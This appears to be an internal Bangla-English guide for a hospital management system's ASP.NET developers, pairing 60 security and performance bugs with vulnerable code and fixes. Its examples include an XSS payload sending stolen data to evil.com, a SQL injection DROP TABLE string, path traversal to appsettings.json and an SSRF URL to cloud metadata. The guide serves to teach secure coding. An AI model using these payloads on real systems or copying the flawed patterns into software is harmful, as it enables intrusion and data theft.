# ASP.NET Common Bugs — Real-World Security & Performance (Bangla)

> Production এ developer যে bug গুলো বার বার করে — আর সেগুলো কীভাবে security ভাঙে বা app slow করে। প্রতিটা entry তে: **Bad code → কেন খারাপ → Fix → HMS context**.
>
> এগুলো শুধু theory না — এই bug গুলোর জন্য real company তে data leak হয়েছে, server crash হয়েছে, hospital system down হয়েছে।

## কীভাবে পড়বেন

- Section 1–6: **Security bugs** (data leak, hijack, injection)
- Section 7–11: **Performance bugs** (slow query, memory leak, thread starvation)
- Section 12: **Concurrency & data integrity**
- Section 13: **Production / deployment bugs**

প্রতিটা bug এর শেষে `HMS:` line আছে — আমাদের project এ কোথায় এই pattern দেখা যেতে পারে।

---

# 🔒 SECURITY BUGS

## 1. SQL Injection — string concatenation দিয়ে query

**Bad:**
```csharp
var sql = $"SELECT * FROM Patients WHERE Name = '{name}'";
var patients = db.Database.SqlQueryRaw<Patient>(sql).ToList();
```

User যদি `name = "'; DROP TABLE Patients; --"` দেয়, পুরো table delete। 2017 এ এক Indian bank এর 3 crore record এভাবে leak হয়েছিল।

**Fix:**
```csharp
var patients = db.Patients.Where(p => p.Name == name).ToList();
// অথবা parameterized:
db.Database.SqlQueryRaw<Patient>("SELECT * FROM Patients WHERE Name = {0}", name);
```

**HMS:** Search box, filter dropdown — যেকোনো user input direct SQL এ ঢোকানো নিষেধ। EF Core LINQ ব্যবহার করুন।

---

## 2. SQL Injection — `FromSqlRaw` দিয়ে interpolation

**Bad:**
```csharp
db.Patients.FromSqlRaw($"SELECT * FROM Patients WHERE Id = {id}").ToList();
```

`FromSqlRaw` interpolation safely handle করে না। Looks safe, isn't.

**Fix:**
```csharp
db.Patients.FromSqlInterpolated($"SELECT * FROM Patients WHERE Id = {id}").ToList();
// অথবা
db.Patients.FromSqlRaw("SELECT * FROM Patients WHERE Id = {0}", id).ToList();
```

---

## 3. Mass Assignment / Over-posting

**Bad:**
```csharp
[HttpPost]
public IActionResult UpdateProfile(User user) {
    db.Users.Update(user);  // user.IsAdmin = true POST করলে?
    db.SaveChanges();
}
```

User browser থেকে `IsAdmin=true` field পাঠালে — সে নিজে admin হয়ে যাবে। GitHub এ 2012 সালে এই bug দিয়ে কেউ Rails core repo এর admin হয়ে গিয়েছিল।

**Fix:** ViewModel/DTO use করুন যেখানে শুধু allowed field আছে।
```csharp
public class UpdateProfileVm { public string Name; public string Email; }

public IActionResult UpdateProfile(UpdateProfileVm vm) {
    var u = db.Users.Find(currentUserId);
    u.Name = vm.Name; u.Email = vm.Email;
    db.SaveChanges();
}
```

**HMS:** আমাদের `Areas/<MOD>/Models/` এর VM pattern এজন্যই — entity directly bind করবেন না।

---

## 4. IDOR — Insecure Direct Object Reference

**Bad:**
```csharp
public IActionResult ViewInvoice(int id) {
    var inv = db.Invoices.Find(id);
    return View(inv);
}
```

Patient A logged in, কিন্তু URL এ `?id=123` দিয়ে Patient B এর invoice দেখতে পাচ্ছে। 2019 First American Financial এ এভাবে 88 crore document leak হয়েছিল।

**Fix:**
```csharp
public IActionResult ViewInvoice(int id) {
    var inv = db.Invoices.FirstOrDefault(i => i.Id == id && i.PatientId == currentPatientId);
    if (inv == null) return Forbid();
    return View(inv);
}
```

**HMS:** PAMS, LIS, ACARE — যেকোনো `Details(id)` action এ ownership check করতে হবে।

---

## 5. Missing `[Authorize]` attribute

**Bad:**
```csharp
[Area("ACARE")]
public class PatientController : Controller {
    public IActionResult Delete(int id) { ... }  // anyone can call!
}
```

**Fix:**
```csharp
[Area("ACARE")]
[Authorize(Roles = "Admin,Receptionist")]
public class PatientController : Controller { ... }
```

বা `Startup.cs` এ global filter:
```csharp
options.Filters.Add(new AuthorizeFilter());  // default: সব authorize
// তারপর public action এ [AllowAnonymous]
```

---

## 6. CSRF — Anti-forgery token না দেওয়া

**Bad:**
```csharp
[HttpPost]
public IActionResult TransferMoney(int toId, decimal amount) { ... }
```

Attacker একটা malicious site বানাল যেখানে hidden form auto-submit হয় logged-in user এর browser থেকে → user এর টাকা চলে গেল।

**Fix:**
```csharp
[HttpPost]
[ValidateAntiForgeryToken]
public IActionResult TransferMoney(int toId, decimal amount) { ... }
```

আর Razor form এ `@Html.AntiForgeryToken()` (form tag helper auto add করে)।

**HMS:** AJAX POST এ token header এ পাঠাতে হবে — `X-CSRF-TOKEN`.

---

## 7. XSS — `Html.Raw` দিয়ে user input render

**Bad:**
```cshtml
<div>@Html.Raw(Model.Comment)</div>
```

User comment এ `<script>fetch('/api/me').then(r=>r.json()).then(d=>fetch('http://evil.com?d='+JSON.stringify(d)))</script>` দিলে — অন্য user এর session, data সব চুরি।

**Fix:** Razor এর `@Model.Comment` (auto-encoded) use করুন। HTML render দরকার হলে HtmlSanitizer library দিয়ে clean করুন।

---

## 8. XSS — JSON inside `<script>` tag

**Bad:**
```cshtml
<script>
    var data = @Html.Raw(Json.Serialize(Model));
</script>
```

Model এ `</script><script>alert(1)</script>` থাকলে break out হবে।

**Fix:**
```cshtml
<script id="data" type="application/json">@Html.Raw(Json.Serialize(Model))</script>
<script>
    var data = JSON.parse(document.getElementById('data').textContent);
</script>
```

---

## 9. Password plaintext store

**Bad:**
```csharp
user.Password = vm.Password;
db.SaveChanges();
```

**Fix:** ASP.NET Identity use করুন (BCrypt/PBKDF2 hash auto)। Custom হলে:
```csharp
user.PasswordHash = BCrypt.Net.BCrypt.HashPassword(vm.Password, workFactor: 12);
```

কখনো MD5/SHA1 use করবেন না — GPU দিয়ে seconds এ crack হয়।

---

## 10. JWT — `none` algorithm accept করা / signature verify না করা

**Bad:**
```csharp
var token = new JwtSecurityToken(jwtString);  // just parses, doesn't verify
var userId = token.Claims.First(c => c.Type == "sub").Value;
```

Attacker token এর payload edit করে `userId=admin` বানাল — verify না করায় accept হলো।

**Fix:**
```csharp
var handler = new JwtSecurityTokenHandler();
var principal = handler.ValidateToken(jwtString, new TokenValidationParameters {
    ValidateIssuerSigningKey = true,
    IssuerSigningKey = key,
    ValidateIssuer = true, ValidateAudience = true,
    ValidateLifetime = true
}, out _);
```

---

## 11. JWT secret hardcoded / weak

**Bad:**
```csharp
"Jwt:Key": "secret123"  // appsettings.json
```

GitHub এ public repo তে commit হলে — যেকেউ valid token বানাতে পারবে।

**Fix:** 256-bit random key, environment variable / Azure Key Vault এ রাখুন। `dotnet user-secrets` development এ।

---

## 12. Cookie — `HttpOnly`, `Secure`, `SameSite` না দেওয়া

**Bad:**
```csharp
Response.Cookies.Append("session", token);
```

JS দিয়ে read করা যাবে (XSS হলে চুরি), HTTP তে যাবে (sniff), cross-site এ যাবে (CSRF)।

**Fix:**
```csharp
Response.Cookies.Append("session", token, new CookieOptions {
    HttpOnly = true,
    Secure = true,
    SameSite = SameSiteMode.Strict,
    Expires = DateTimeOffset.UtcNow.AddHours(8)
});
```

---

## 13. Open Redirect

**Bad:**
```csharp
public IActionResult Login(string returnUrl) {
    // ... after auth
    return Redirect(returnUrl);  // ?returnUrl=http://evil.com
}
```

Phishing — login page real, কিন্তু পরে evil site এ পাঠাচ্ছে।

**Fix:**
```csharp
if (Url.IsLocalUrl(returnUrl)) return Redirect(returnUrl);
return RedirectToAction("Index", "Home");
```

**HMS:** আমাদের `project_registration_returnurl` flow এ এটা check করা আছে কি না verify করুন।

---

## 14. File upload — extension only check

**Bad:**
```csharp
if (file.FileName.EndsWith(".jpg")) { /* save */ }
```

`shell.aspx;.jpg` upload করে IIS misconfiguration এ execute হতে পারে। অথবা `.svg` এ embedded JS।

**Fix:**
- Magic bytes check (file content first 4-8 bytes)
- Web-accessible না এমন folder এ store
- Random filename, original name database এ
- `Content-Disposition: attachment` দিয়ে serve

---

## 15. Path Traversal

**Bad:**
```csharp
public IActionResult Download(string file) {
    var path = Path.Combine("uploads", file);
    return PhysicalFile(path, "application/octet-stream");
}
```

`?file=../../../appsettings.json` → connection string চুরি।

**Fix:**
```csharp
var safe = Path.GetFileName(file);  // strips ../
var fullPath = Path.GetFullPath(Path.Combine(uploadDir, safe));
if (!fullPath.StartsWith(uploadDir)) return Forbid();
```

---

## 16. SSRF — Server-Side Request Forgery

**Bad:**
```csharp
public async Task<IActionResult> Preview(string url) {
    var html = await httpClient.GetStringAsync(url);
    return Content(html);
}
```

`?url=http://169.254.169.254/latest/meta-data/` → AWS metadata service থেকে IAM credentials চুরি (Capital One 2019 — 10 কোটি customer data)।

**Fix:** Allowlist domain, internal IP block, redirect follow off।

---

## 17. XXE — XML External Entity

**Bad:**
```csharp
var doc = new XmlDocument();
doc.LoadXml(userInput);  // default DTD enabled in old .NET
```

**Fix:** .NET 4.5.2+ default safe, কিন্তু explicit:
```csharp
var settings = new XmlReaderSettings { DtdProcessing = DtdProcessing.Prohibit };
```

---

## 18. Insecure Deserialization

**Bad:**
```csharp
var obj = BinaryFormatter.Deserialize(stream);  // user-controlled stream
```

`BinaryFormatter` deprecated — RCE vector। `JavaScriptSerializer` with `TypeNameHandling.All` ও বিপজ্জনক।

**Fix:** `System.Text.Json` বা Newtonsoft default settings এ।

---

## 19. Sensitive data in logs

**Bad:**
```csharp
_logger.LogInformation("Login attempt: {Email} pwd={Pwd}", email, password);
```

Log files এ password, credit card, JWT — যে log access পাবে সব পাবে।

**Fix:** Serilog destructuring policy দিয়ে sensitive field mask, বা log করার আগে redact।

**HMS:** Patient PHI — name, NID, phone — ও sensitive। Log এ minimum রাখুন।

---

## 20. Stack trace user কে দেখানো

**Bad:** `app.UseDeveloperExceptionPage()` production এ।

Exception এ DB connection string, file path, internal version — সব expose। Reconnaissance এর gold mine।

**Fix:**
```csharp
if (env.IsDevelopment()) app.UseDeveloperExceptionPage();
else { app.UseExceptionHandler("/Error"); app.UseHsts(); }
```

---

## 21. CORS — `AllowAnyOrigin` + credentials

**Bad:**
```csharp
options.AddPolicy("any", p => p.AllowAnyOrigin().AllowAnyHeader().AllowAnyMethod().AllowCredentials());
```

আসলে browser block করবে এই combination, কিন্তু `AllowAnyOrigin` API key/cookie auth এর সাথে dangerous।

**Fix:** Explicit allowlist:
```csharp
p.WithOrigins("https://hms.example.com").AllowCredentials();
```

---

## 22. Rate limiting absent

**Bad:** Login endpoint এ unlimited try।

Brute force — 1 second এ 1000 password try। Credential stuffing।

**Fix:** .NET 7+ built-in rate limiter, বা AspNetCoreRateLimit package।
```csharp
options.AddFixedWindowLimiter("login", o => { o.Window = TimeSpan.FromMinutes(1); o.PermitLimit = 5; });
```

---

## 23. Timing attack — string comparison

**Bad:**
```csharp
if (apiKey == storedKey) { ... }
```

`==` early-return — character match হলে time slightly বেশি। Network timing দিয়ে char by char crack করা যায়।

**Fix:**
```csharp
CryptographicOperations.FixedTimeEquals(
    Encoding.UTF8.GetBytes(apiKey),
    Encoding.UTF8.GetBytes(storedKey));
```

---

## 24. Connection string in source / committed

**Bad:** `appsettings.json` এ prod password, git এ commit।

**Fix:** `appsettings.Production.json` (gitignored), env variable, Azure Key Vault। `dotnet user-secrets` dev এ।

**HMS:** আমাদের `.gitignore` চেক করুন — `appsettings.*.json` সব ignored কি না।

---

## 25. Missing security headers

**Bad:** No `X-Content-Type-Options`, `X-Frame-Options`, `Content-Security-Policy`।

Click-jacking (iframe এ HMS load করে fake button), MIME sniffing attack।

**Fix:** Middleware:
```csharp
app.Use(async (ctx, next) => {
    ctx.Response.Headers["X-Content-Type-Options"] = "nosniff";
    ctx.Response.Headers["X-Frame-Options"] = "DENY";
    ctx.Response.Headers["Referrer-Policy"] = "no-referrer";
    await next();
});
```

---

## 26. Session fixation

**Bad:** Login এর পর session ID change না করা — attacker pre-set ID দিয়ে hijack।

**Fix:** ASP.NET Identity sign-in এ auto-rotate। Custom হলে login successful এর পর `HttpContext.Session.Clear()` + new session।

---

# ⚡ PERFORMANCE BUGS

## 27. N+1 Query

**Bad:**
```csharp
var admissions = db.Admissions.ToList();
foreach (var a in admissions) {
    Console.WriteLine(a.Patient.Name);  // each lazy-load = 1 query
}
```

100 admission = 101 query। Page load 5 second → 50 second।

**Fix:**
```csharp
var admissions = db.Admissions.Include(a => a.Patient).ToList();
```

**HMS:** PAMS dashboard, LIS LabOrder list — যেকোনো list page এ navigation property access করলে `Include` লাগবে।

---

## 28. `.ToList()` early — entire table load

**Bad:**
```csharp
var active = db.Patients.ToList().Where(p => p.IsActive).Take(10);
```

10 lakh patient memory তে এসে তারপর filter। OOM।

**Fix:**
```csharp
var active = db.Patients.Where(p => p.IsActive).Take(10).ToList();
```

LINQ-to-SQL → LINQ-to-Objects boundary সবসময় খেয়াল রাখুন।

---

## 29. Missing index on FK / WHERE column

**Bad:** `LabOrder.PatientId` এ index নাই, তাও `WHERE PatientId = @id` query।

10 লাখ row এ table scan = seconds।

**Fix:** EF Core এ:
```csharp
modelBuilder.Entity<LabOrder>().HasIndex(x => x.PatientId);
```

**HMS:** Migration তে যেসব new FK add করছি — index আছে কি check করুন।

---

## 30. `Include` chain — Cartesian explosion

**Bad:**
```csharp
db.Patients.Include(p => p.Admissions).Include(p => p.LabOrders).ToList();
```

Patient × Admissions × LabOrders rows return — 100 patient × 10 admission × 20 lab = 20,000 row, duplicate data।

**Fix:** EF Core 5+ `AsSplitQuery()`:
```csharp
db.Patients.Include(p => p.Admissions).Include(p => p.LabOrders)
   .AsSplitQuery().ToList();
```

---

## 31. Tracking unnecessarily

**Bad:** Read-only list এ tracking on (default)।

EF change tracker memory এ snapshot রাখে — 10,000 row × 50 column = বড় overhead।

**Fix:**
```csharp
db.Patients.AsNoTracking().ToList();
```

DbContext-wide:
```csharp
options.UseQueryTrackingBehavior(QueryTrackingBehavior.NoTracking);
```

---

## 32. `SaveChanges()` loop এর ভিতরে

**Bad:**
```csharp
foreach (var item in items) {
    db.Items.Add(item);
    db.SaveChanges();  // round-trip per item
}
```

1000 item = 1000 round-trip = মিনিট।

**Fix:**
```csharp
db.Items.AddRange(items);
db.SaveChanges();  // 1 round-trip
```

বড় bulk হলে `EFCore.BulkExtensions` বা `SqlBulkCopy`।

---

## 33. `async void`

**Bad:**
```csharp
public async void DoWork() { await ...; }
```

Exception lost — process crash, debug অসম্ভব। Caller `await` করতে পারে না।

**Fix:** Event handler ছাড়া সব জায়গায় `async Task`।

---

## 34. `.Result` / `.Wait()` — sync over async

**Bad:**
```csharp
public IActionResult Index() {
    var data = service.GetDataAsync().Result;  // 💀
    return View(data);
}
```

Thread pool starvation, deadlock (ASP.NET classic এ definite, Core এ মাঝে মাঝে)। Production এ load বাড়লে app freeze।

**Fix:** Top-to-bottom async:
```csharp
public async Task<IActionResult> Index() {
    var data = await service.GetDataAsync();
    return View(data);
}
```

---

## 35. `HttpClient` per-request `new`

**Bad:**
```csharp
public async Task<string> Get() {
    using var client = new HttpClient();
    return await client.GetStringAsync(url);
}
```

Socket exhaustion — TIME_WAIT এ আটকে থাকে, port পাবে না, eventually app dead। Microsoft এর own service এ এই bug দিয়ে outage হয়েছে।

**Fix:** `IHttpClientFactory` inject করুন:
```csharp
services.AddHttpClient("api", c => c.BaseAddress = new Uri(...));
// usage
var client = factory.CreateClient("api");
```

---

## 36. DbContext as Singleton

**Bad:**
```csharp
services.AddSingleton<ApplicationDbContext>();
```

Not thread-safe। Multi-user request এ corruption, "context is being used by multiple threads" exception।

**Fix:** `AddDbContext` (default Scoped)। **HMS** এ এটাই pattern।

---

## 37. `DbContext` long-lived (background loop)

**Bad:** Worker service এ class field হিসেবে DbContext inject।

Change tracker accumulate — memory leak। Stale entity।

**Fix:** Per-iteration scope create:
```csharp
using var scope = serviceProvider.CreateScope();
var db = scope.ServiceProvider.GetRequiredService<ApplicationDbContext>();
```

---

## 38. Blocking IO in async method

**Bad:**
```csharp
public async Task<IActionResult> Index() {
    var content = System.IO.File.ReadAllText(path);  // sync!
    await ...;
}
```

Thread block — async এর সব benefit gone।

**Fix:** `await File.ReadAllTextAsync(path)`.

---

## 39. `async` চেইনে cancellation token না forward করা

**Bad:**
```csharp
public async Task<List<Patient>> Get() {
    return await db.Patients.ToListAsync();
}
```

User browser tab close করলেও query চলতেই থাকে — server resource waste।

**Fix:**
```csharp
public async Task<List<Patient>> Get(CancellationToken ct) {
    return await db.Patients.ToListAsync(ct);
}
```

Controller action এ `CancellationToken` parameter — ASP.NET Core auto bind করে।

---

## 40. Memory leak — static event subscription

**Bad:**
```csharp
public class MyService {
    public MyService() { SomeStaticClass.Event += Handler; }
    private void Handler(...) { ... }
}
```

Static event scoped object কে hold — GC কখনো collect করবে না।

**Fix:** Constructor এ subscribe করলে `IDisposable` implement করে unsubscribe।

---

## 41. Large file load full memory তে

**Bad:**
```csharp
var bytes = await file.OpenReadStream().ReadAllBytesAsync();  // 500MB file = 500MB RAM
```

**Fix:** Stream copy:
```csharp
using var fs = System.IO.File.Create(path);
await file.CopyToAsync(fs);
```

---

## 42. No response caching / output caching

**Bad:** Prescription dropdown list — every page load থেকে DB hit, 10,000 user × 10 page = 1 lakh query।

**Fix:** `IMemoryCache` or `IDistributedCache`:
```csharp
var list = await cache.GetOrCreateAsync("drugs", async e => {
    e.AbsoluteExpirationRelativeToNow = TimeSpan.FromMinutes(30);
    return await db.Drugs.ToListAsync();
});
```

**HMS:** RBAC permission, dropdown master data — cache candidate।

---

## 43. Cache stampede

**Bad:** Cache expire হওয়ার সাথে সাথে 1000 request একসাথে DB hit।

**Fix:** Lock দিয়ে single rebuilder, বা probabilistic early expiration।

---

## 44. Logging — high-volume Information level production এ

**Bad:** Every request, every query — Information log। Disk full, log writes block request thread।

**Fix:** Production এ Warning+. Hot path Debug level এ। Serilog filter দিয়ে exclude।

---

## 45. String concatenation in loop

**Bad:**
```csharp
string result = "";
foreach (var x in items) result += x.ToString();  // O(n²)
```

10,000 item = কয়েক second।

**Fix:** `StringBuilder` বা `string.Join`।

---

## 46. LINQ `Count() > 0` instead of `Any()`

**Bad:**
```csharp
if (db.Patients.Where(p => p.IsActive).Count() > 0) { ... }
```

পুরো count হিসাব করে। `Any()` first match এ stop।

**Fix:** `if (db.Patients.Any(p => p.IsActive)) { ... }`

---

## 47. LINQ — projection না করে full entity load

**Bad:**
```csharp
var names = db.Patients.ToList().Select(p => p.Name);
```

50 column load করে শুধু Name নিচ্ছে।

**Fix:**
```csharp
var names = db.Patients.Select(p => p.Name).ToList();
```

---

## 48. Pagination নাই

**Bad:** `db.LabOrders.ToList()` — table 50 lakh row হলে?

**Fix:** Always `.Skip(offset).Take(pageSize)`. Default page size enforce করুন।

---

## 49. No connection pooling tuning / connection leak

**Bad:**
```csharp
var conn = new SqlConnection(cs);
conn.Open();
// no using, no close
```

Pool exhaust → "timeout expired waiting for connection"।

**Fix:** `using var conn = new SqlConnection(cs);` সবসময়। EF Core auto handle করে যদি DI দিয়ে inject করেন।

---

## 50. Synchronous DB call in Razor view

**Bad:**
```cshtml
@{ var doctors = Db.Doctors.ToList(); }
```

View render thread DB hit — render slow, no testability।

**Fix:** Controller এ load করে ViewModel এ পাঠান।

---

# 🔄 CONCURRENCY & DATA INTEGRITY

## 51. Race condition — read-modify-write

**Bad:**
```csharp
var bed = db.Beds.Find(id);
if (bed.IsAvailable) {
    bed.IsAvailable = false;
    db.SaveChanges();
}
```

দুই user একসাথে — দুজনই available দেখল, দুজনই book করল। 1 bed, 2 patient।

**Fix:** Concurrency token (RowVersion) বা DB-level lock:
```csharp
public byte[] RowVersion { get; set; }  // entity
modelBuilder.Entity<Bed>().Property(b => b.RowVersion).IsRowVersion();
// SaveChanges throws DbUpdateConcurrencyException → retry
```

**HMS:** Bed allocation, queue token, invoice number — সব এই pattern এ vulnerable।

---

## 52. Number generator race

**Bad:**
```csharp
var last = db.Patients.Max(p => p.PatientNo);
var next = last + 1;
```

Two parallel request → same `next` → duplicate PatientNo।

**Fix:** DB sequence, identity column, বা SQL `INSERT ... OUTPUT` with unique constraint + retry।

**HMS:** `GenerateNumberService` — concurrency safe কি check করুন।

---

## 53. Transaction না দিয়ে multi-step update

**Bad:**
```csharp
db.Invoices.Add(inv); db.SaveChanges();
db.Payments.Add(pay); db.SaveChanges();  // crash এর পর? Invoice আছে, payment নাই।
```

**Fix:**
```csharp
using var tx = db.Database.BeginTransaction();
try {
    db.Invoices.Add(inv); db.SaveChanges();
    db.Payments.Add(pay); db.SaveChanges();
    tx.Commit();
} catch { tx.Rollback(); throw; }
```

বা single `SaveChanges()` এ both — EF auto-transaction।

---

## 54. `DateTime.Now` vs `DateTime.UtcNow`

**Bad:** Server timezone change → reports broken। Daylight saving এ duplicate hour।

**Fix:** Storage এ সবসময় `UtcNow`, display এ user timezone এ convert।

---

## 55. `DateTime` comparison এ Kind ignore

**Bad:** `DateTime.Now > someDb.UtcDate` — wrong result।

**Fix:** Both UTC, বা explicit `.ToUniversalTime()`।

---

# 🚀 PRODUCTION / DEPLOYMENT BUGS

## 56. `IConfiguration` reload না হওয়া

**Bad:** Config change করতে app restart দরকার।

**Fix:** `IOptionsMonitor<T>` use করুন (vs `IOptions<T>`)।

---

## 57. Health check নাই / wrong

**Bad:** `/health` endpoint নাই, বা শুধু `200 OK` return — DB down তাও healthy।

**Fix:**
```csharp
services.AddHealthChecks()
    .AddDbContextCheck<ApplicationDbContext>()
    .AddSqlServer(connectionString);
app.MapHealthChecks("/health");
```

---

## 58. Background service exception swallow

**Bad:** `BackgroundService` এ exception → silent crash, service dead, কেউ জানে না।

**Fix:** `try/catch` + log + restart logic, বা `Host.UseConsoleLifetime` এ shut down হোক যাতে orchestrator restart করে।

---

## 59. Static file serve from outside wwwroot

**Bad:** `app.UseStaticFiles(new StaticFileOptions { FileProvider = new PhysicalFileProvider("C:\\") });`

Whole drive expose।

**Fix:** Specific safe folder, বা `wwwroot` only।

---

## 60. Production এ `DeveloperExceptionPage` / Swagger open

**Bad:** Swagger UI সবার জন্য খোলা — সব endpoint, schema reveal।

**Fix:** Production এ disable, বা auth দিয়ে protect:
```csharp
if (env.IsDevelopment()) app.UseSwagger().UseSwaggerUI();
```

---

# 📋 Quick checklist (PR review এর সময়)

- [ ] User input direct SQL/HTML/path এ ঢুকছে না?
- [ ] Action এ `[Authorize]` + ownership check আছে?
- [ ] POST এ `[ValidateAntiForgeryToken]`?
- [ ] Entity directly bind নয় — VM use করেছি?
- [ ] List query তে `Include` + projection + pagination?
- [ ] `async` সব জায়গায় — no `.Result`/`.Wait()`?
- [ ] `HttpClient` factory দিয়ে?
- [ ] Multi-step DB write এ transaction?
- [ ] Concurrency token যেখানে দরকার (bed, number)?
- [ ] Production এ stack trace, swagger off?

---

## আরও পড়ুন

- OWASP Top 10 — owasp.org/www-project-top-ten
- Microsoft "Performance best practices for ASP.NET Core" — docs.microsoft.com
- Stephen Cleary, "There Is No Thread" — async pitfalls
- HMS এর `CLAUDE.md` + `docs/CREATE_FEATURE_GUIDE.md` — আমাদের convention
